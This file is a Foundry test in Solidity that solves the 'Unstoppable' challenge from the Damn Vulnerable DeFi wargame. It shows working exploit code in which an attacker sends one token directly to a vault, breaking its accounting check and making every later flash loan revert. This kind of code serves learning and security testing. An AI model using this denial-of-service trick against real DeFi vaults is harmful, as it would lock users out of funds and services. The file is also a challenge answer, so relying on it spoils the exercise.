// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test} from "forge-std/Test.sol";
import {UnstoppableVault} from "../src/UnstoppableVault.sol";
import {UnstoppableMonitor} from "../src/UnstoppableMonitor.sol";
import {ERC20} from "solmate/tokens/ERC20.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156.sol";

// Concrete ERC20 for testing (solmate ERC20 is abstract)
contract MockToken is ERC20 {
    constructor() ERC20("Damn Valuable Token", "DVT", 18) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract UnstoppableTest is Test {
    UnstoppableVault vault;
    UnstoppableMonitor monitor;
    MockToken token;

    address owner = makeAddr("owner");
    address feeRecipient = makeAddr("feeRecipient");
    address attacker = makeAddr("attacker");

    uint256 constant INITIAL_SUPPLY = 1_000_000e18;
    uint256 constant DEPOSIT_AMOUNT = 100_000e18;

    function setUp() public {
        token = new MockToken();
        vault = new UnstoppableVault(token, owner, feeRecipient);
        monitor = new UnstoppableMonitor(address(vault));

        token.mint(address(this), INITIAL_SUPPLY);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(DEPOSIT_AMOUNT, address(this));

        // Give attacker 1 token so they can send it directly to the vault
        token.transfer(attacker, 1);
    }

    function test_UnstoppableExploit() public {
        // Step 1: Attacker sends 1 token directly to vault (bypass deposit)
        vm.prank(attacker);
        token.transfer(address(vault), 1);

        // Step 2: Invariant is broken (balanceOf > convertToShares(totalSupply))
        assertGt(
            vault.totalAssets(),
            vault.convertToShares(vault.totalSupply()),
            "Invariant broken"
        );

        // Step 3: Any flashLoan call now reverts with InvalidBalance (DoS)
        vm.prank(attacker);
        vm.expectRevert(UnstoppableVault.InvalidBalance.selector);
        vault.flashLoan(IERC3156FlashBorrower(attacker), address(token), 1, "");
    }
}